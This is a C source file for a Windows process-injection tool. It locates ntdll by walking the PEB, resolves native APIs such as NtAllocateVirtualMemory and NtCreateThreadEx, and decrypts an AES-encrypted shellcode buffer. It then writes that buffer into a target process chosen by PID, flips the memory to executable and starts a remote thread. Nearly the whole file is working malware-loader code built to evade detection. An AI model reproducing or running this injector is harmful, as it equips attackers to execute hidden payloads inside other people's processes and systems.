#include <stdio.h>
#include <stdlib.h>

#define WIN32_NO_STATUS
#include <Windows.h>
#undef WIN32_NO_STATUS

#include <winternl.h>
#include <ntstatus.h>
#include <bcrypt.h>
#include "bum.h"
#include "aes.h"

#pragma comment(lib, "bcrypt.lib")


BOOL IsStringEqual(IN LPCWSTR Str1, IN LPCWSTR Str2) {
    if (Str1 == NULL || Str2 == NULL)
        return FALSE;

    return CompareStringOrdinal(Str1, -1, Str2, -1, TRUE) == CSTR_EQUAL;
}

HMODULE CustomGetModuleHandle(IN LPCWSTR szModuleName) {
    PPEB pPeb = (PPEB)(__readgsqword(0x60));
    PPEB_LDR_DATA pLdr = (PPEB_LDR_DATA)(pPeb->Ldr);
    PLDR_DATA_TABLE_ENTRY pDte = (PLDR_DATA_TABLE_ENTRY)(pLdr->InMemoryOrderModuleList.Flink);

    while (pDte) {
        if (pDte->FullDllName.Length != 0) {
            wprintf(L"[+] %s \n", pDte->FullDllName.Buffer);
            if (IsStringEqual(pDte->FullDllName.Buffer, szModuleName)) {
                wprintf(L"[+] Dll Found: %s at 0x%p \n", pDte->FullDllName.Buffer, pDte->Reserved2[0]);
                return (HMODULE)pDte->Reserved2[0];
            }
        }
        else {
            break;
        }
        pDte = *(PLDR_DATA_TABLE_ENTRY*)(pDte);
    }
    return NULL;
}

FARPROC CustomGetProcAddress(IN HMODULE hModule, IN LPCSTR LpApiName) {
    PBYTE pBase = (PBYTE)hModule;

    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)pBase;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(pBase + dosHeader->e_lfanew);
    IMAGE_OPTIONAL_HEADER optionHeader = ntHeaders->OptionalHeader;

    PIMAGE_EXPORT_DIRECTORY exportDirectory = (PIMAGE_EXPORT_DIRECTORY)(pBase + optionHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
    printf("Number of Functions: %d\n", exportDirectory->NumberOfFunctions);

    PDWORD FunctionNameArray = (PDWORD)(pBase + exportDirectory->AddressOfNames);
    PDWORD FunctionAddrressArray = (PDWORD)(pBase + exportDirectory->AddressOfFunctions);
    PWORD FunctionNameOrdinalsArray = (PWORD)(pBase + exportDirectory->AddressOfNameOrdinals);

    for (DWORD i = 0; i < exportDirectory->NumberOfFunctions; i++) {
        char* pFunctionName = (char*)(pBase + FunctionNameArray[i]);
        DWORD wFunctionOrdinal = FunctionNameOrdinalsArray[i];
        PVOID pFunctionAddress = (PVOID)(pBase + FunctionAddrressArray[wFunctionOrdinal]);
        if (strcmp(LpApiName, pFunctionName) == 0) {
            printf("[%d] Name: %s | Ordinal: %d | Address: 0x%p \n", i, pFunctionName, wFunctionOrdinal, pFunctionAddress);
            return pFunctionAddress;
        }
    }
    return NULL;
}

int main(int argc, char* argv[]) {
    if (argc < 2) {
        printf("usage: %s <pid>\n", argv[0]);
        return EXIT_FAILURE;
    }

    DWORD PID = (DWORD)atoi(argv[1]);
    PBYTE  pShellcode = (PBYTE)buf;
    SIZE_T sShellcode = sizeof(buf);
    SIZE_T sNumberOfBytesWritten = 0;
    HANDLE hProcess = NULL;
    NTSTATUS STATUS = 0;
    OBJECT_ATTRIBUTES oa = { 0 };
    oa.Length = sizeof(oa);
    CLIENT_ID ci = { 0 };
    ci.UniqueProcess = (HANDLE)(ULONG_PTR)PID;
    PVOID buffer = NULL;
    SIZE_T bufferSize = 1000;
    PULONG NumOfByteWritten;
    PULONG OLDPROC = 0;

    HANDLE hModule = CustomGetModuleHandle(L"ntdll.dll");

    fnOpenProcess pNtOpenProcess = (fnOpenProcess)GetProcAddress(hModule, "NtOpenProcess");
    fnNtAllocateVirtualMemory pNtAllocateVirtualMemory = (fnNtAllocateVirtualMemory)GetProcAddress(hModule, "NtAllocateVirtualMemory");
    fnNtProtectVirtualMemory pNtProtectVirtualMemory = (fnNtProtectVirtualMemory)GetProcAddress(hModule, "NtProtectVirtualMemory");
    fnNtWriteVirtualMemory pNtWriteVirtualMemory = (fnNtWriteVirtualMemory)GetProcAddress(hModule, "NtWriteVirtualMemory");
    fnNtCreateThreadEx pNtCreateThreadEx = (fnNtCreateThreadEx)GetProcAddress(hModule, "NtCreateThreadEx");

    printf("pNtOpenProcess: 0x%p \n", pNtOpenProcess);
    printf("pNtAllocateVirtualMemory: 0x%p \n", pNtAllocateVirtualMemory);
    printf("pNtWriteVirtualMemory: 0x%p \n", pNtWriteVirtualMemory);
    printf("pNtProtectVirtualMemory: 0x%p \n", pNtProtectVirtualMemory);
    printf("pNtCreateThreadEx: 0x%p \n", pNtCreateThreadEx);

    PBYTE pPlain = NULL;
    DWORD cbPlain = 0;

    STATUS = pNtOpenProcess(&hProcess, PROCESS_ALL_ACCESS, &oa, &ci);
    if (STATUS != STATUS_SUCCESS) {
        printf("openprocess failed 0x%08X\n", (unsigned)STATUS);
        return EXIT_FAILURE;
    }
    printf("Got handle to process \n");

    if (!SimpleDecryption(buf, sizeof(buf), pKey, pIv, &pPlain, &cbPlain)) {
        printf("decryption failed\n");
        return EXIT_FAILURE;
    }
    printf("[+] Decrypted %lu bytes at 0x%p\n", cbPlain, pPlain);

    SIZE_T bytesWritten = 0;
    ULONG  oldProtect = 0;
    HANDLE hThread = NULL;

    // size the allocation to the decrypted payload
    bufferSize = cbPlain;

    STATUS = pNtAllocateVirtualMemory(hProcess, &buffer, 0, &bufferSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (STATUS != STATUS_SUCCESS) { printf("alloc 0x%08X\n", (unsigned)STATUS); return EXIT_FAILURE; }
    printf("Memory allocated RW at 0x%p \n", buffer);

    // write the DECRYPTED buffer, with the DECRYPTED size
    STATUS = pNtWriteVirtualMemory(hProcess, buffer, pPlain, cbPlain, &bytesWritten);
    if (STATUS != STATUS_SUCCESS) { printf("write 0x%08X\n", (unsigned)STATUS); return EXIT_FAILURE; }
    printf("Wrote %zu bytes to memory\n", bytesWritten);

    // protect the allocated region (bufferSize, not sShellcode)
    STATUS = pNtProtectVirtualMemory(hProcess, &buffer, &bufferSize,
        PAGE_EXECUTE_READ, &oldProtect);
    if (STATUS != STATUS_SUCCESS) { printf("protect 0x%08X\n", (unsigned)STATUS); return EXIT_FAILURE; }
    printf("Protections flipped RX\n");

    // thread handle needs THREAD_ALL_ACCESS, not GENERIC_WRITE
    STATUS = pNtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, hProcess,
        buffer, NULL, 0, 0, 0, 0, NULL);
    if (STATUS != STATUS_SUCCESS) { printf("thread 0x%08X\n", (unsigned)STATUS); return EXIT_FAILURE; }

    HeapFree(GetProcessHeap(), 0, pPlain);
    WaitForSingleObject(hThread, INFINITE);

    getchar();
    return EXIT_SUCCESS;
}
